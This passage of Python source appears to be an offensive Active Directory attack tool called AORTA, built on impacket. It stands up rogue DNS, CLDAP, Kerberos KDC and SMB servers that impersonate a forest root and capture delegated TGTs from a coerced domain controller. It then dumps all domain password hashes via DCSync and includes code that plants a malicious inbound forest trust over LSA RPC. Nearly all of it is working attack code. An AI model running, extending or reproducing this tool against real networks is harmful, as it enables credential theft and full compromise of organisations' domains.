    authenticator = der_decode(authnPlain, asn1Spec=Authenticator())[0]

    cksum = authenticator['cksum']
    if not cksum.isValue:
        raise LootError('authenticator has no GSSAPI checksum')
    if int(cksum['cksumtype']) != 32771:
        raise LootError('checksum is not KRB5 type: %d' % int(cksum['cksumtype']))

    checksum = bytes(cksum['checksum'])
    if len(checksum) < 28:
        raise LootError('truncated GSSAPI authenticator checksum')
    flags = struct.unpack('<L', checksum[20:24])[0]
    if not flags & GSS_C_DELEG_FLAG:
        raise LootError('no delegated credentials in the AP-REQ (GSS_C_DELEG_FLAG unset)')
    if struct.unpack('<H', checksum[24:26])[0] != 1:
        raise LootError('unsupported GSSAPI delegation option')
    dlen = struct.unpack('<H', checksum[26:28])[0]
    if dlen == 0 or dlen > len(checksum) - 28:
        raise LootError('invalid delegated-credential length in GSSAPI checksum')

    creds = der_decode(checksum[28:28 + dlen], asn1Spec=KRB_CRED())[0]
    if not creds['tickets'].isValue:
        raise LootError('delegated KRB-CRED contains no ticket')
    encPartPlain = _enctype_table[int(creds['enc-part']['etype'])].decrypt(sessionKey, 14, bytes(creds['enc-part']['cipher']))
    encPart = der_decode(encPartPlain, asn1Spec=EncKrbCredPart())[0]
    if not encPart['ticket-info'].isValue:
        raise LootError('delegated KRB-CRED contains no ticket info')

    tinfo = encPart['ticket-info'][0]
    username = '/'.join(str(i) for i in tinfo['pname']['name-string'])
    realm = str(tinfo['prealm'])
    sname = types.Principal([str(i) for i in tinfo['sname']['name-string']], type=int(tinfo['sname']['name-type']))

    filename = _safeFilename('%s@%s_%s' % (username, realm, sname)) + '.ccache'
    ccache = _krbCredToCcache(creds['tickets'][0], tinfo)
    ccache.saveFile(filename)
    return filename, username, realm.upper()


class SmbCaptureServer(threading.Thread):
    def __init__(self, bindIp, serviceKey, onTicket, realm, servicePrincipal):
        threading.Thread.__init__(self)
        self.daemon = True
        self.bindIp = bindIp
        self.serviceKey = serviceKey
        self.onTicket = onTicket
        self.realm = realm
        self.servicePrincipal = servicePrincipal
        self.server = None
        self._lock = threading.Lock()
        self._fired = False

    def start(self):
        smbConfig = configparser.ConfigParser()
        smbConfig.add_section('global')
        smbConfig.set('global', 'server_name', 'server_name')
        smbConfig.set('global', 'server_os', 'UNIX')
        smbConfig.set('global', 'server_domain', 'WORKGROUP')
        smbConfig.set('global', 'log_file', 'None')
        smbConfig.set('global', 'credentials_file', '')
        smbConfig.set('global', 'SMB2Support', 'True')
        smbConfig.add_section('IPC$')
        smbConfig.set('IPC$', 'comment', '')
        smbConfig.set('IPC$', 'read only', 'yes')
        smbConfig.set('IPC$', 'share type', '3')
        smbConfig.set('IPC$', 'path', '')

        self.server = SMBSERVER((self.bindIp, 445), config_parser=smbConfig)
        logging.getLogger('impacket.smbserver').setLevel(logging.CRITICAL)
        self.server.processConfigFile()
        self.server.hookSmb2Command(smb3.SMB2_NEGOTIATE, self._negotiate)
        self.server.hookSmb2Command(smb3.SMB2_SESSION_SETUP, self._sessionSetup)
        threading.Thread.start(self)

    def stop(self):
        srv, self.server = self.server, None
        if srv is None:
            return
        try:
            srv.shutdown()
            self.join(timeout=5)
        except Exception as exc:
            logging.debug('SMB capture stop: %s' % exc)

    def run(self):
        server = self.server
        if server is None:
            return
        logging.debug('Setting up SMB Server')
        server.daemon_threads = True
        server.serve_forever()
        server.server_close()

    def _negotiate(self, connId, smbServer, recvPacket, isSMB1=False):
        connData = smbServer.getConnectionData(connId, checkStatus=False)
        logging.info('SMBD: Received connection from %s' % connData['ClientIP'])

        respPacket = smb3.SMB2Packet()
        respPacket['Flags'] = smb3.SMB2_FLAGS_SERVER_TO_REDIR
        respPacket['Status'] = STATUS_SUCCESS
        respPacket['CreditRequestResponse'] = 1
        respPacket['Command'] = smb3.SMB2_NEGOTIATE
        respPacket['SessionID'] = 0
        respPacket['MessageID'] = 0 if isSMB1 else recvPacket['MessageID']
        respPacket['TreeID'] = 0

        respSMBCommand = smb3.SMB2Negotiate_Response()
        respSMBCommand['SecurityMode'] = smb3.SMB2_NEGOTIATE_SIGNING_ENABLED

        if isSMB1 is True:
            smbCommand = smb.SMBCommand(recvPacket['Data'][0])
            dialects = smbCommand['Data'].split(b'\x02')
            if b'SMB 2.002\x00' in dialects or b'SMB 2.???\x00' in dialects:
                respSMBCommand['DialectRevision'] = smb3.SMB2_DIALECT_002
            else:
                raise Exception('Client does not support SMB2, fallbacking')
        else:
            respSMBCommand['DialectRevision'] = smb3.SMB2_DIALECT_002

        respSMBCommand['ServerGuid'] = secrets.token_bytes(16)
        respSMBCommand['Capabilities'] = 0
        respSMBCommand['MaxTransactSize'] = 65536
        respSMBCommand['MaxReadSize'] = 65536
        respSMBCommand['MaxWriteSize'] = 65536
        respSMBCommand['SystemTime'] = getFileTime(calendar.timegm(time.gmtime()))
        respSMBCommand['ServerStartTime'] = getFileTime(calendar.timegm(time.gmtime()))
        respSMBCommand['SecurityBufferOffset'] = 0x80

        blob = GSSAPIHeader_SPNEGO_Init2()
        blob['tokenOid'] = '1.3.6.1.5.5.2'
        blob['innerContextToken']['mechTypes'].extend([MechType(MECH_KRB5), MechType(MECH_MS_KRB5), MechType(MECH_NTLMSSP)])
        blob['innerContextToken']['negHints']['hintName'] = 'not_defined_in_RFC4178@please_ignore'
        respSMBCommand['Buffer'] = der_encode(blob)
        respSMBCommand['SecurityBufferLength'] = len(respSMBCommand['Buffer'])

        respPacket['Data'] = respSMBCommand
        smbServer.setConnectionData(connId, connData)
        return None, [respPacket], STATUS_SUCCESS

    def _sessionSetup(self, connId, smbServer, recvPacket):
        connData = smbServer.getConnectionData(connId, checkStatus=False)
        respSMBCommand = smb3.SMB2SessionSetup_Response()
        sessionSetupData = smb3.SMB2SessionSetup(recvPacket['Data'])
        connData['Capabilities'] = sessionSetupData['Capabilities']
        securityBlob = sessionSetupData['Buffer']

        if securityBlob[0:1] != b'\x60':
            respSMBCommand['SecurityBufferOffset'] = 0x48
            respSMBCommand['SecurityBufferLength'] = 0
            respSMBCommand['Buffer'] = b''
            return [respSMBCommand], None, STATUS_LOGON_FAILURE

        try:
            blob = der_decode(securityBlob, asn1Spec=GSSAPIHeader_SPNEGO_Init())[0]
            mechTypes = blob['innerContextToken']['negTokenInit']['mechTypes']
            mechToken = blob['innerContextToken']['negTokenInit']['mechToken']
        except Exception as exc:
            raise Exception('could not parse SPNEGO negTokenInit: %s' % exc)

        if len(mechTypes) > 0 and str(mechTypes[0]) not in (MECH_KRB5, MECH_MS_KRB5, MECH_KRB5_USER2USER):
            respToken = NegotiationToken()
            respToken['negTokenResp']['negResult'] = 'request_mic'
            respToken['negTokenResp']['supportedMech'] = MECH_KRB5
            respTokenData = der_encode(respToken)
            respSMBCommand['SecurityBufferOffset'] = 0x48
            respSMBCommand['SecurityBufferLength'] = len(respTokenData)
            respSMBCommand['Buffer'] = respTokenData
            smbServer.setConnectionData(connId, connData)
            return [respSMBCommand], None, STATUS_MORE_PROCESSING_REQUIRED

        try:
            path, username, domain = captureDelegatedTicket(mechToken.asOctets() if mechToken.isValue else b'', self.serviceKey)
        except StaleTicketError as exc:
            logging.warning('%s; returning KRB_AP_ERR_MODIFIED so the DC drops it and re-requests' % exc)
            respToken = NegotiationToken()
            respToken['negTokenResp']['negResult'] = 'reject'
            respToken['negTokenResp']['responseToken'] = gssKrbErrorToken(self.realm, self.servicePrincipal, KRB_AP_ERR_MODIFIED)
            respTokenData = der_encode(respToken)
            respSMBCommand['SecurityBufferOffset'] = 0x48
            respSMBCommand['SecurityBufferLength'] = len(respTokenData)
            respSMBCommand['Buffer'] = respTokenData
            smbServer.setConnectionData(connId, connData)
            return [respSMBCommand], None, STATUS_LOGON_FAILURE
        except Exception as exc:
            logging.warning('Ticket capture failed: %s' % exc)
            respToken = NegotiationToken()
            respToken['negTokenResp']['negResult'] = 'reject'
            respTokenData = der_encode(respToken)
            respSMBCommand['SecurityBufferOffset'] = 0x48
            respSMBCommand['SecurityBufferLength'] = len(respTokenData)
            respSMBCommand['Buffer'] = respTokenData
            smbServer.setConnectionData(connId, connData)
            return [respSMBCommand], None, STATUS_LOGON_FAILURE

        logging.debug('Got delegated TGT for %s@%s' % (username, domain))
        logging.debug('Saving ticket in %s' % path)
        smbServer.setConnectionData(connId, connData)
        self._ticketSaved(path, username, domain)

        respToken = NegotiationToken()
        respToken['negTokenResp']['negResult'] = 'accept_completed'
        respTokenData = der_encode(respToken)
        respSMBCommand['SecurityBufferOffset'] = 0x48
        respSMBCommand['SecurityBufferLength'] = len(respTokenData)
        respSMBCommand['Buffer'] = respTokenData
        return [respSMBCommand], None, STATUS_SUCCESS

    def _ticketSaved(self, path, username, domain):
        with self._lock:
            if self._fired:
                return
            self._fired = True
        try:
            self.onTicket(path, username, domain)
        except Exception:
            logging.debug('onTicket callback failed', exc_info=True)


class _UDPHandler(socketserver.BaseRequestHandler):
    def handle(self):
        data, sock = self.request
        try:
            answer = self.server.responder(data, self.client_address, self.server.cfg)
        except Exception:
            logging.debug('%s handler error' % self.server.label, exc_info=True)
            return
        if answer is not None:
            sock.sendto(answer, self.client_address)


class _UDPServer(socketserver.ThreadingUDPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, addr, cfg, responder, label):
        self.cfg = cfg
        self.responder = responder
        self.label = label
        socketserver.ThreadingUDPServer.__init__(self, addr, _UDPHandler)


class _KDCHandler(socketserver.StreamRequestHandler):
    def handle(self):
        hdr = self.rfile.read(4)
        if len(hdr) != 4:
            return
        size = int.from_bytes(hdr, 'big')
        if size == 0 or size > MAX_RECORD:
            return
        record = self.rfile.read(size)
        if len(record) != size:
            return
        try:
            response = self.server.kdc.handleRecord(record)
        except Exception:
            logging.debug('KDC handler error', exc_info=True)
            return
        if response is not None:
            self.wfile.write(len(response).to_bytes(4, 'big') + response)


class _KDCServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(self, addr, kdc):
        self.kdc = kdc
        socketserver.ThreadingTCPServer.__init__(self, addr, _KDCHandler)


class AORTA:
    def __init__(self, target, options):
        self.__target = target
        self.__dump = options.dump
        self.__outputfile = options.outputfile
        self.__captured = {}
        self.__event = threading.Event()
        self.__servers = []
        self.__smb = None

        self.ip = options.attacker_ip
        self.domain = options.realm.lower().rstrip('.')
        self.realm = self.domain.upper()
        dcFqdn = options.attacker_dc if options.attacker_dc else 'dc01.%s' % self.domain
        self.dcFqdn = dcFqdn.lower().rstrip('.')
        self.dcName = self.dcFqdn.split('.')[0].upper()
        self.netbiosDomain = (options.netbios if options.netbios else self.domain.split('.')[0]).upper()
        self.site = SITE
        self.servicePrincipal = ('cifs', self.dcFqdn)
        self.serviceKey = hashlib.sha256(('aorta/cifs/%s@%s' % (self.dcFqdn, self.realm)).encode()).digest()
        self.domainGuid = uuid.uuid4().bytes_le
        self.victimRealm = options.victim_realm.upper()
        self.victimDcFqdn = options.victim_dc.lower().rstrip('.') if options.victim_dc else None
        self.trustKey = deriveTrustKey(options.trust_password.encode(), self.victimRealm, self.realm)

    def run(self):
        try:
            self.__servers.append(_UDPServer((self.ip, 53), self, dnsRespond, 'DNS'))
            self.__servers.append(_UDPServer((self.ip, 389), self, cldapRespond, 'CLDAP'))
            self.__servers.append(_KDCServer((self.ip, 88), Kdc(self)))
            self.__smb = SmbCaptureServer(self.ip, self.serviceKey, self.__onTicket, self.realm, self.servicePrincipal)
            self.__smb.start()
        except OSError as exc:
            logging.error('Failed to bind on %s: %s' % (self.ip, exc))
            self.__shutdown()
            return

        for srv in self.__servers:
            t = threading.Thread(target=srv.serve_forever)
            t.daemon = True
            t.start()

        logging.info('Impersonating forest root %s as %s on %s' % (self.realm, self.dcFqdn, self.ip))
        logging.info('Waiting for the coerced DC authentication (Ctrl-C to stop)')
        try:
            while not self.__event.wait(0.5):
                pass
        except KeyboardInterrupt:
            logging.info('Exiting...')
        finally:
            self.__shutdown()

        if not self.__event.is_set():
            return

        principal = '%s@%s' % (self.__captured['user'], self.__captured['domain'])
        logging.info('Captured delegated TGT for %s -> %s' % (principal, self.__captured['path']))
        if self.__dump:
            self.__dcsync()
        else:
            logging.info('Run: KRB5CCNAME=%s secretsdump.py -k -no-pass %s' % (self.__captured['path'], self.__dcTarget()))

    def __dcTarget(self):
        if self.victimDcFqdn:
            return self.victimDcFqdn
        user = self.__captured.get('user', '')
        if user.endswith('$'):
            return '%s.%s' % (user[:-1].lower(), self.victimRealm.lower())
        return self.__target

    def __onTicket(self, path, user, domain):
        self.__captured['path'] = path
        self.__captured['user'] = user
        self.__captured['domain'] = domain
        self.__event.set()

    def __shutdown(self):
        for srv in self.__servers:
            try:
                srv.shutdown()
                srv.server_close()
            except Exception:
                pass
        if self.__smb is not None:
            self.__smb.stop()

    def __dcsync(self):
        from impacket.smbconnection import SMBConnection
        from impacket.examples.secretsdump import NTDSHashes, RemoteOperations

        os.environ['KRB5CCNAME'] = self.__captured['path']
        domain = self.victimRealm.lower()
        remoteName = self.__dcTarget()
        logging.info('Dumping Domain Credentials from %s via DRSUAPI' % remoteName)

        remoteOps = None
        ntds = None
        try:
            smbConnection = SMBConnection(remoteName, self.__target)
            smbConnection.kerberosLogin('', '', domain, '', '', aesKey='', kdcHost=self.__target, useCache=True)
            remoteOps = RemoteOperations(smbConnection, True, self.__target)
            ntds = NTDSHashes(None, None, isRemote=True, history=False, noLMHash=True, remoteOps=remoteOps,
                              useVSSMethod=False, justNTLM=False, pwdLastSet=False, printUserStatus=False,
                              outputFileName=self.__outputfile)
            ntds.dump()
        except Exception as exc:
            logging.error('DCSync failed: %s' % exc)
        finally:
            try:
                if ntds is not None:
                    ntds.finish()
            except Exception:
                pass
            try:
                if remoteOps is not None:
                    remoteOps.finish()
            except Exception:
                pass


MSRPC_UUID_DNSSERVER = uuidtup_to_bin(('50abc2a4-574d-40b3-9d66-ee4fd5fba076', '5.0'))
POLICY_ACCESS = 0x02000000

TRUST_DIRECTION_INBOUND = 1
TRUST_TYPE_UPLEVEL = 2
TRUST_ATTRIBUTES_AORTA = 0x808
TRUSTED_ALL_ACCESS = 0x000F003F

STATUS_ACCESS_DENIED = 0xC0000022
STATUS_INVALID_DOMAIN_STATE = 0xC00000DD
STATUS_OBJECT_NAME_COLLISION = 0xC0000035


def _rpcSetCreds(rpctransport, options):
    doKerberos = options.k or options.aesKey is not None
    if options.aesKey is not None:
        rpctransport.set_credentials(options.username, '', options.victim_realm, aesKey=options.aesKey)
    elif options.hashes is not None:
        lm, nt = options.hashes.split(':', 1) if ':' in options.hashes else ('', options.hashes)
        rpctransport.set_credentials(options.username, '', options.victim_realm, lmhash=lm, nthash=nt)
    elif options.password is not None:
        rpctransport.set_credentials(options.username, options.password, options.victim_realm)
    else:
        rpctransport.set_credentials(options.username, '', options.victim_realm)
    if doKerberos:
        rpctransport.set_kerberos(True, options.kdc)
    return rpctransport


def lsaConnect(options):
    rpctransport = transport.DCERPCTransportFactory('ncacn_np:%s[\\PIPE\\lsarpc]' % options.rpcHost)
    _rpcSetCreds(rpctransport, options)
    dce = rpctransport.get_dce_rpc()
    dce.connect()
    dce.bind(lsad.MSRPC_UUID_LSAD)
    policyHandle = lsad.hLsarOpenPolicy2(dce, POLICY_ACCESS)['PolicyHandle']
    return dce, policyHandle


def dnsConnect(options):
    stringBinding = epm.hept_map(options.rpcHost, MSRPC_UUID_DNSSERVER, protocol='ncacn_ip_tcp')
    rpctransport = transport.DCERPCTransportFactory(stringBinding)
    _rpcSetCreds(rpctransport, options)
    dce = rpctransport.get_dce_rpc()
    if options.aesKey is not None or options.k:
        dce.set_auth_type(RPC_C_AUTHN_GSS_NEGOTIATE)
    dce.set_auth_level(6)
    dce.connect()
    dce.bind(MSRPC_UUID_DNSSERVER)
    return dce


def makeRpcSid(sidStr):
    parts = sidStr.split('-')
    sid = RPC_SID()
    sid['Revision'] = int(parts[1])
    sid['SubAuthorityCount'] = len(parts) - 3
    sid['IdentifierAuthority'] = b'\x00\x00\x00\x00\x00' + bytes([int(parts[2])])
    sid['SubAuthority'] = [int(x) for x in parts[3:]]
    return sid


def makeTrustString(s):
    u = RPC_UNICODE_STRING()
    u['Data'] = s
    u.fields['MaximumLength'] = len(s) * 2 + 2
    wstr = u.fields['Data'].fields['Data']
    wstr.fields['MaximumCount'] = len(s) + 1
    return u


def filetimeNow():
    epoch = datetime.datetime(1601, 1, 1, tzinfo=datetime.timezone.utc)
    delta = datetime.datetime.now(datetime.timezone.utc) - epoch
    return int(delta.total_seconds() * 10000000)


class PLSAPR_TRUSTED_DOMAIN_INFORMATION_EX(NDRPOINTER):
    referent = (('Data', LSAPR_TRUSTED_DOMAIN_INFORMATION_EX),)


class LsarCreateTrustedDomainEx(NDRCALL):
    opnum = 51
    structure = (
        ('PolicyHandle', LSAPR_HANDLE),
        ('TrustedDomainInformation', LSAPR_TRUSTED_DOMAIN_INFORMATION_EX),
        ('AuthenticationInformation', LSAPR_TRUSTED_DOMAIN_AUTH_INFORMATION),
        ('DesiredAccess', ACCESS_MASK),
    )


class LsarCreateTrustedDomainExResponse(NDRCALL):
    structure = (('TrustedDomainHandle', LSAPR_HANDLE), ('ErrorCode', NTSTATUS))


class LSA_FOREST_TRUST_RECORD(NDRSTRUCT):
    structure = (
        ('Flags', ULONG),
        ('ForestTrustType', LSA_FOREST_TRUST_RECORD_TYPE),
        ('Time', LARGE_INTEGER),
        ('UnionTag', ULONG),
        ('TopLevelName', RPC_UNICODE_STRING),
    )


class PLSA_FOREST_TRUST_RECORD(NDRPOINTER):
    referent = (('Data', LSA_FOREST_TRUST_RECORD),)


class LSA_FOREST_TRUST_RECORD_ARRAY(NDRUniConformantArray):
    item = PLSA_FOREST_TRUST_RECORD


class PLSA_FOREST_TRUST_RECORD_ARRAY(NDRPOINTER):
    referent = (('Data', LSA_FOREST_TRUST_RECORD_ARRAY),)


class LSA_FOREST_TRUST_INFORMATION(NDRSTRUCT):
    structure = (('RecordCount', ULONG), ('Entries', PLSA_FOREST_TRUST_RECORD_ARRAY))


class LSA_FOREST_TRUST_COLLISION_INFORMATION(NDRSTRUCT):
    structure = (('RecordCount', ULONG), ('Entries', NDRPOINTER))


class PLSA_FOREST_TRUST_COLLISION_INFORMATION(NDRPOINTER):
    referent = (('Data', LSA_FOREST_TRUST_COLLISION_INFORMATION),)


class LsarSetForestTrustInformation(NDRCALL):
    opnum = 74
    structure = (
        ('PolicyHandle', LSAPR_HANDLE),
        ('TrustedDomainName', RPC_UNICODE_STRING),
        ('HighestRecordType', LSA_FOREST_TRUST_RECORD_TYPE),
        ('ForestTrustInfo', LSA_FOREST_TRUST_INFORMATION),
        ('CheckOnly', BOOLEAN),
    )


class LsarSetForestTrustInformationResponse(NDRCALL):
    structure = (('CollisionInfo', PLSA_FOREST_TRUST_COLLISION_INFORMATION), ('ErrorCode', NTSTATUS))


DELETE_ACCESS = 0x00010000
TRUST_DIRECTIONS = {0: 'disabled', 1: 'inbound', 2: 'outbound', 3: 'bidirectional'}


class LsarOpenTrustedDomain(NDRCALL):
    opnum = 25
    structure = (
        ('PolicyHandle', LSAPR_HANDLE),
        ('TrustedDomainSid', RPC_SID),
        ('DesiredAccess', ACCESS_MASK),
    )


class LsarOpenTrustedDomainResponse(NDRCALL):
    structure = (('TrustedDomainHandle', LSAPR_HANDLE), ('ErrorCode', NTSTATUS))


class LsarDeleteObject(NDRCALL):
    opnum = 34
    structure = (('ObjectHandle', LSAPR_HANDLE),)


class LsarDeleteObjectResponse(NDRCALL):
    structure = (('ObjectHandle', LSAPR_HANDLE), ('ErrorCode', NTSTATUS))


def deleteTrustBySid(dce, policyHandle, sidStr):
    openReq = LsarOpenTrustedDomain()
    openReq['PolicyHandle'] = policyHandle
    openReq['TrustedDomainSid'] = makeRpcSid(sidStr)
    openReq['DesiredAccess'] = DELETE_ACCESS
    handle = dce.request(openReq)['TrustedDomainHandle']
    delReq = LsarDeleteObject()
    delReq['ObjectHandle'] = handle
    dce.request(delReq)


def enumerateTrusts(dce, policyHandle):
    try:
        resp = lsad.hLsarEnumerateTrustedDomainsEx(dce, policyHandle)
    except DCERPCException as exc:
        if getattr(exc, 'error_code', None) == 0x8000001A:
            return []
        raise
    buf = resp['EnumerationBuffer']
    if not buf['Entries']:
        return []
    return list(buf['EnumerationBuffer'])


class AortaTrust:
    def __init__(self, options):
        self.__options = options
        self.__force = options.force
        self.__sid = options.sid
        self.__domain = options.victim_realm
        self.__attackerDomain = options.realm
        self.__attackerNetbios = options.netbios if options.netbios else options.realm.split('.')[0].upper()
        self.__trustPassword = options.trust_password

    def create(self):
        logging.info('Creating inbound forest trust %s -> %s (trustAttributes 0x%x)' % (self.__attackerDomain, self.__domain, TRUST_ATTRIBUTES_AORTA))
        dce, policyHandle = lsaConnect(self.__options)
        try:
            self.__createTrust(dce, policyHandle)
        finally:
            dce.disconnect()

    def list(self):
        dce, policyHandle = lsaConnect(self.__options)
        try:
            trusts = enumerateTrusts(dce, policyHandle)
            logging.info('Trusted domains on %s: %d' % (self.__options.rpcHost, len(trusts)))
            for e in trusts:
                sid = e['Sid']
                sidStr = sid.formatCanonical() if sid is not None else '(none)'
                direction = TRUST_DIRECTIONS.get(int(e['TrustDirection']), int(e['TrustDirection']))
                logging.info('  %s (%s) sid=%s direction=%s attributes=0x%x' % (e['Name'], e['FlatName'], sidStr, direction, int(e['TrustAttributes'])))
        finally:
            dce.disconnect()

    def delete(self):
        logging.info('Deleting trust with SID %s' % self.__sid)
        dce, policyHandle = lsaConnect(self.__options)
        try:
            try:
                deleteTrustBySid(dce, policyHandle, self.__sid)
                logging.info('Trust deleted')
            except DCERPCException as exc:
                logging.error('Delete failed: %s' % exc)
        finally:
            dce.disconnect()

    def __createTrust(self, dce, policyHandle):
        tdi = LSAPR_TRUSTED_DOMAIN_INFORMATION_EX()
        tdi['Name'] = self.__attackerDomain
        tdi['FlatName'] = self.__attackerNetbios
        tdi['Sid'] = makeRpcSid(self.__sid)
        tdi['TrustDirection'] = TRUST_DIRECTION_INBOUND
        tdi['TrustType'] = TRUST_TYPE_UPLEVEL
        tdi['TrustAttributes'] = TRUST_ATTRIBUTES_AORTA

        authInfo = LSAPR_AUTH_INFORMATION()
        authInfo['LastUpdateTime'] = 0
        authInfo['AuthType'] = 2
        pwdBytes = self.__trustPassword.encode('utf-16-le')
        authInfo['AuthInfoLength'] = len(pwdBytes)
        authInfo['AuthInfo'] = pwdBytes

        tai = LSAPR_TRUSTED_DOMAIN_AUTH_INFORMATION()
        tai['IncomingAuthInfos'] = 1
        tai['IncomingAuthenticationInformation'] = authInfo
        tai['IncomingPreviousAuthenticationInformation'] = NULL
        tai['OutgoingAuthInfos'] = 0
        tai['OutgoingAuthenticationInformation'] = NULL
        tai['OutgoingPreviousAuthenticationInformation'] = NULL

        request = LsarCreateTrustedDomainEx()
        request['PolicyHandle'] = policyHandle
        request['TrustedDomainInformation'] = tdi
        request['AuthenticationInformation'] = tai
        request['DesiredAccess'] = TRUSTED_ALL_ACCESS

        try:
            dce.request(request)
        except DCERPCException as exc:
            code = getattr(exc, 'error_code', None)
            if code == STATUS_OBJECT_NAME_COLLISION:
                if not self.__force:
                    logging.error('A trust for %s already exists (use -force to replace it)' % self.__attackerDomain)
                    return
                logging.info('Trust exists; -force given, deleting SID %s and recreating' % self.__sid)
                try:
                    deleteTrustBySid(dce, policyHandle, self.__sid)
                except DCERPCException as delExc:
                    logging.error('Force-delete failed: %s' % delExc)
                    return
                try:
                    dce.request(request)
                except DCERPCException as recExc:
                    logging.error('Recreate failed: %s' % recExc)
                    return
            elif code == STATUS_ACCESS_DENIED:
                logging.error('Access denied - is the account in Incoming Forest Trust Builders?')
                return
            elif code == STATUS_INVALID_DOMAIN_STATE:
                logging.error('Invalid domain state - the forest functional level may not allow this')
                return
            else:
                logging.error('LsarCreateTrustedDomainEx failed: %s' % exc)
                return
        logging.info('Trust created, TGT delegation enabled')
        self.__setForestTrustInfo(dce, policyHandle)

    def __setForestTrustInfo(self, dce, policyHandle):
        rec = LSA_FOREST_TRUST_RECORD()
        rec['Flags'] = 0
        rec['ForestTrustType'] = 0
        rec['Time'] = filetimeNow()
        rec['UnionTag'] = 0
        rec['TopLevelName'] = makeTrustString(self.__attackerDomain)

        info = LSA_FOREST_TRUST_INFORMATION()
        info['RecordCount'] = 1
        p = PLSA_FOREST_TRUST_RECORD()
        p['Data'] = rec
        info['Entries'] = [p]

        request = LsarSetForestTrustInformation()
        request['PolicyHandle'] = policyHandle
        request['TrustedDomainName'] = makeTrustString(self.__attackerDomain)
        request['HighestRecordType'] = 0
        request['ForestTrustInfo'] = info
        request['CheckOnly'] = 0
        try:
            resp = dce.request(request)
        except DCERPCException as exc:
            logging.error('LsarSetForestTrustInformation failed: %s' % exc)
            return
        code = resp['ErrorCode'] & 0xFFFFFFFF
        if code == 0:
            logging.info('Forest trust top-level-name record set for %s' % self.__attackerDomain)
        else:
            logging.error('LsarSetForestTrustInformation failed: 0x%08x' % code)


DNS_CLIENT_VERSION_DOTNET = 0x00060000
DNS_ZONE_TYPE_FORWARDER = 4
DNSSRV_TYPEID_NULL = 0
DNSSRV_TYPEID_DWORD = 1
DNSSRV_TYPEID_ZONE_CREATE_DOTNET = 26
DNSSRV_TYPEID_ZONE_LIST = 27
DNS_ERROR_ZONE_ALREADY_EXISTS = 9619
DNS_ERROR_ZONE_DOES_NOT_EXIST = 9601
W_E_ACCESS_DENIED = 5


def ipToDword(ip):
    return struct.unpack('<I', socket.inet_aton(ip))[0]


class _NZ_STR(STR):
    def __setitem__(self, key, value):
        if key == 'Data' and isinstance(value, str):
            value = value + '\x00'
        return STR.__setitem__(self, key, value)


class _NZ_WSTR(WSTR):
    def __setitem__(self, key, value):
        if key == 'Data' and isinstance(value, str):
            value = value + '\x00'
        return WSTR.__setitem__(self, key, value)


class DNS_LPSTR(NDRPOINTER):
    referent = (('Data', _NZ_STR),)


class DNS_LPWSTR(NDRPOINTER):
    referent = (('Data', _NZ_WSTR),)


class DWORD_ARRAY(NDRUniConformantArray):
    item = '<L'


class IP4_ARRAY(NDRSTRUCT):
    structure = (('AddrCount', ULONG), ('AddrArray', DWORD_ARRAY))


class PIP4_ARRAY(NDRPOINTER):
    referent = (('Data', IP4_ARRAY),)


class RESERVED32(NDRUniFixedArray):
    def getDataLen(self, data, offset=0):
        return 32 * 4


class DNS_RPC_ZONE_CREATE_INFO_DOTNET(NDRSTRUCT):
    structure = (
        ('dwRpcStructureVersion', ULONG),
        ('dwReserved0', ULONG),
        ('pszZoneName', DNS_LPSTR),
        ('dwZoneType', ULONG),
        ('fAllowUpdate', NDRSMALL),
        ('fAging', ULONG),
        ('dwFlags', ULONG),
        ('pszDataFile', DNS_LPSTR),
        ('fDsIntegrated', ULONG),
        ('fLoadExisting', ULONG),
        ('pszAdmin', DNS_LPSTR),
        ('aipMasters', PIP4_ARRAY),
        ('aipSecondaries', PIP4_ARRAY),
        ('fSecureSecondaries', ULONG),
        ('fNotifyLevel', ULONG),
        ('dwTimeout', ULONG),
        ('fRecurseAfterForwarding', ULONG),
        ('dwDpFlags', ULONG),
        ('pszDpFqdn', DNS_LPSTR),
        ('dwReserved', RESERVED32),
    )


class PDNS_RPC_ZONE_CREATE_INFO_DOTNET(NDRPOINTER):
    referent = (('Data', DNS_RPC_ZONE_CREATE_INFO_DOTNET),)


class DNS_RPC_ZONE_DOTNET(NDRSTRUCT):
    structure = (
        ('dwRpcStructureVersion', ULONG),
        ('dwReserved0', ULONG),
        ('pszZoneName', DNS_LPWSTR),
        ('Flags', ULONG),
        ('ZoneType', NDRSMALL),
        ('Version', NDRSMALL),
        ('dwDpFlags', ULONG),
        ('pszDpFqdn', DNS_LPSTR),
    )


class PDNS_RPC_ZONE_DOTNET(NDRPOINTER):
    referent = (('Data', DNS_RPC_ZONE_DOTNET),)


class PZONE_ARRAY(NDRUniConformantArray):
    item = PDNS_RPC_ZONE_DOTNET


class DNS_RPC_ZONE_LIST_DOTNET(NDRSTRUCT):
    structure = (
        ('dwRpcStructureVersion', ULONG),
        ('dwReserved0', ULONG),
        ('dwZoneCount', ULONG),
        ('ZoneArray', PZONE_ARRAY),
    )


class PDNS_RPC_ZONE_LIST_DOTNET(NDRPOINTER):
    referent = (('Data', DNS_RPC_ZONE_LIST_DOTNET),)


class DNSSRV_RPC_UNION(NDRUNION):
    commonHdr = (('tag', ULONG),)
    union = {
        DNSSRV_TYPEID_NULL: ('Null', NDRPOINTER),
        DNSSRV_TYPEID_DWORD: ('Dword', ULONG),
        DNSSRV_TYPEID_ZONE_CREATE_DOTNET: ('ZoneCreate', PDNS_RPC_ZONE_CREATE_INFO_DOTNET),
        DNSSRV_TYPEID_ZONE_LIST: ('ZoneList', PDNS_RPC_ZONE_LIST_DOTNET),
    }


class DnssrvOperation2(NDRCALL):
    opnum = 5
    structure = (
        ('dwClientVersion', ULONG),
        ('dwSettingFlags', ULONG),
        ('pwszServerName', DNS_LPWSTR),
        ('pszZone', DNS_LPSTR),
        ('dwContext', ULONG),
        ('pszOperation', DNS_LPSTR),
        ('dwTypeId', ULONG),
        ('pData', DNSSRV_RPC_UNION),
    )


class DnssrvOperation2Response(NDRCALL):
    structure = (('ErrorCode', DWORD),)


class DnssrvComplexOperation2(NDRCALL):
    opnum = 7
    structure = (
        ('dwClientVersion', ULONG),
        ('dwSettingFlags', ULONG),
        ('pwszServerName', DNS_LPWSTR),
        ('pszZone', DNS_LPSTR),
        ('pszOperation', DNS_LPSTR),
        ('dwTypeIn', ULONG),
        ('pDataIn', DNSSRV_RPC_UNION),
    )


class DnssrvComplexOperation2Response(NDRCALL):
    structure = (('pdwTypeOut', DWORD), ('ppDataOut', DNSSRV_RPC_UNION), ('ErrorCode', DWORD))


